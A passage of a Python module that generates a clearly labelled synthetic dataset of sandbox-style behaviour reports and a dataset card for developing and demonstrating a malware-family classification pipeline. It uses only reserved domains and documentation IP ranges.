    file_paths = created + modified + deleted
    calls: list[dict[str, Any]] = []
    timestamp = 0.5
    for index, api in enumerate(sequence):
        timestamp += float(rng.uniform(0.05, 2.0))
        category = category_for(api)
        arguments: dict[str, Any] = {}
        if category == "file" and file_paths:
            arguments["FileName"] = file_paths[index % len(file_paths)]
        elif category == "registry" and registry:
            arguments["RegKey"] = registry[index % len(registry)]
        elif category == "network":
            if domains:
                arguments["HostName"] = domains[index % len(domains)]
            if ips:
                arguments["IpAddress"] = ips[index % len(ips)]
            if ports:
                arguments["Port"] = int(ports[index % len(ports)])
        elif category == "process" and children:
            arguments["CommandLine"] = children[index % len(children)]
        elif category == "crypto":
            arguments["Provider"] = "Microsoft Enhanced RSA and AES Cryptographic Provider"
        if injected and api in {"CreateRemoteThread", "WriteProcessMemory", "VirtualAllocEx"}:
            arguments["ProcessName"] = injected[index % len(injected)]
        calls.append(
            {
                "api": api,
                "category": category,
                "timestamp": round(timestamp, 3),
                "arguments": arguments,
            }
        )

    processes: list[dict[str, Any]] = [
        {
            "process_id": int(1000 + report_id),
            "process_name": f"{row['sample_id']}.exe",
            "first_seen": 0.1,
            "calls": calls,
        }
    ]
    summary: dict[str, Any] = {
        "files": list(dict.fromkeys(created + modified)),
        "keys": registry,
        "mutexes": [f"Global\\{family}_{report_id}"],
        "executed_commands": children,
    }

    network: dict[str, Any] = {}
    if domains:
        network["dns"] = [
            {"request": domain, "type": "A", "answers": [{"data": ip} for ip in ips[:2]]}
            for domain in domains
        ]
    if http_hosts:
        network["http"] = [
            {"host": host.replace("https://", "").split("/")[0], "uri": host, "method": "GET"}
            for host in http_hosts
        ]
    if ips:
        network["hosts"] = ips
    if ports:
        network["tcp"] = [
            {"dst": f"{ips[i % len(ips)] if ips else '192.0.2.10'}:{port}", "dport": int(port)}
            for i, port in enumerate(ports)
        ]

    score = row["sandbox_score"]
    score_value = round(float(score), 2) if not pd.isna(score) else 6.0
    size = row["sample_size_bytes"]
    size_value = int(size) if not pd.isna(size) else 100_000
    duration = row["sandbox_duration_sec"]
    duration_value = int(duration) if not pd.isna(duration) else 90

    return {
        "info": {
            "id": int(report_id),
            "score": score_value,
            "malscore": score_value,
            "duration": duration_value,
            "machine": {"name": "win10-sandbox", "label": "synthetic"},
        },
        "target": {
            "file": {
                "name": f"{row['sample_id']}.exe",
                "sha256": hashlib.sha256(str(row["sample_id"]).encode("utf-8")).hexdigest(),
                "size": size_value,
            }
        },
        "behavior": {"processes": processes, "summary": summary},
        "network": network,
        "metadata": {
            "synthetic": True,
            "family": family,
            "disclaimer": DISCLAIMER,
        },
    }


def write_cuckoo_reports(
    frame: pd.DataFrame,
    out_dir: Path = config.CUCKOO_DIR,
    *,
    per_family: int = 10,
    seed: int = config.RANDOM_SEED,
) -> dict[str, Any]:
    """Write a deterministic Cuckoo/CAPE-style JSON subset plus a labels sidecar."""
    if out_dir.exists():
        shutil.rmtree(out_dir)
    ensure_dir(out_dir)
    rng = np.random.default_rng(seed + 7)
    base = frame[~frame["sample_id"].str.contains(r"-dup$|-near$", regex=True)]

    labels_rows: list[dict[str, str]] = []
    written = 0
    for family_index, family in enumerate(config.FAMILIES):
        subset = base[base["family"] == family].sort_values("sample_id")
        if subset.empty:
            continue
        n = min(per_family, len(subset))
        chosen = subset.sample(n=n, random_state=seed + family_index)
        family_dir = ensure_dir(out_dir / family)
        for _, row in chosen.iterrows():
            written += 1
            report = _build_cuckoo_report(row, report_id=written, rng=rng)
            filename = f"{family}__{row['sample_id']}.json"
            path = family_dir / filename
            save_json(report, path, indent=2)
            labels_rows.append(
                {
                    "filename": filename,
                    "sample_id": str(row["sample_id"]),
                    "family": family,
                }
            )

    labels_path = out_dir / "labels.csv"
    pd.DataFrame(labels_rows).to_csv(labels_path, index=False, encoding="utf-8")
    logger.info("Wrote %d Cuckoo/CAPE-style reports to %s", written, out_dir)
    return {"reports": written, "labels": str(labels_path)}


def write_dataset_card(frame: pd.DataFrame, path: Path = config.SYNTHETIC_DIR / "dataset_card.md") -> Path:
    """Document provenance, generation logic and limitations of the demo data."""
    counts = frame["family"].value_counts().reindex(config.FAMILY_ORDER).fillna(0).astype(int)
    lines = [
        "# Synthetic Behavioural Malware Dataset",
        "",
        f"> **{DISCLAIMER}**",
        "",
        "This dataset exists so the pipeline can be developed and demonstrated without",
        "running real malware. It is generated by `src/generate_synthetic.py`.",
        "",
        "## Generation parameters",
        "",
        f"- Random seed: `{config.RANDOM_SEED}`",
        f"- Samples: `{len(frame):,}` (including 40 exact and 30 near duplicates)",
        f"- Families: {', '.join(config.FAMILIES)}",
        "- API sequences: 45-145 ordered calls, family-conditioned phase templates plus 2.5% noise",
        "- IOCs: derived from API semantics and family profiles, with 3-8% telemetry dropout",
        "- Domains: reserved `.example` / `.test` / `.invalid` names only",
        "- IPs: RFC 5737 documentation ranges and RFC 1918 private ranges only",
        "",
        "## Class distribution",
        "",
        "| Family | Samples | Share |",
        "|---|---:|---:|",
    ]
    for family, count in counts.items():
        lines.append(f"| {family} | {count:,} | {100 * count / len(frame):.1f}% |")
    lines.extend(
        [
            "",
            "## Intended use",
            "",
            "Pipeline development, unit tests, UI demos and teaching. Results on this data",
            "are **not** evidence about real-world malware detection performance.",
            "",
            "## Known limitations",
            "",
            "- Behaviour is template-driven, so families are linearly separable more easily than in reality.",
            "- No packing, sandbox evasion, environment checks or concept drift are simulated in depth.",
            "- IOC counts are correlated with the API vocabulary by construction.",
            "- Only six Windows families are represented.",
            "",
            "## Replacing with real data",
            "",
            "See the README section *Using a real dataset*. Any CSV with an API sequence",
            "column, or a folder of Cuckoo/CAPE reports, can be loaded with `python -m src.data`.",
            "",
        ]
    )
    ensure_dir(path.parent)
    path.write_text("\n".join(lines), encoding="utf-8")
    logger.info("Wrote dataset card: %s", path)
    return path


def write_synthetic_dataset(
    out_dir: Path = config.SYNTHETIC_DIR,
    *,
    seed: int = config.RANDOM_SEED,
    per_family: int = 10,
    include_duplicates: bool = True,
) -> dict[str, Any]:
    """Generate CSV + JSON reports + dataset card under ``out_dir``."""
    ensure_dir(out_dir)
    frame = generate_dataset(seed=seed, include_duplicates=include_duplicates)
    csv_path = write_synthetic_csv(frame, out_dir / "api_sequences.csv")
    reports = write_cuckoo_reports(frame, out_dir / "cuckoo_reports", per_family=per_family, seed=seed)
    card_path = write_dataset_card(frame, out_dir / "dataset_card.md")
    print("\n" + "=" * 78)
    print(DISCLAIMER)
    print("=" * 78)
    print(f"Samples : {len(frame):,}")
    print(f"CSV     : {csv_path}")
    print(f"Reports : {reports['reports']} JSON files in {out_dir / 'cuckoo_reports'}")
    print(f"Card    : {card_path}")
    print("\nNext: python -m src.data --input data/raw/synthetic/api_sequences.csv")
    return {"samples": len(frame), "csv": str(csv_path), **reports}


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def _build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Generate the SYNTHETIC demo dataset.")
    parser.add_argument("--out", default=str(config.SYNTHETIC_DIR), help="Output directory")
    parser.add_argument("--seed", type=int, default=config.RANDOM_SEED)
    parser.add_argument("--reports-per-family", type=int, default=10)
    parser.add_argument(
        "--no-duplicates",
        action="store_true",
        help="Do not inject the exact/near duplicates used by leakage tests",
    )
    return parser


def main(argv: Sequence[str] | None = None) -> int:
    args = _build_parser().parse_args(argv)
    write_synthetic_dataset(
        Path(args.out),
        seed=args.seed,
        per_family=args.reports_per_family,
        include_duplicates=not args.no_duplicates,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
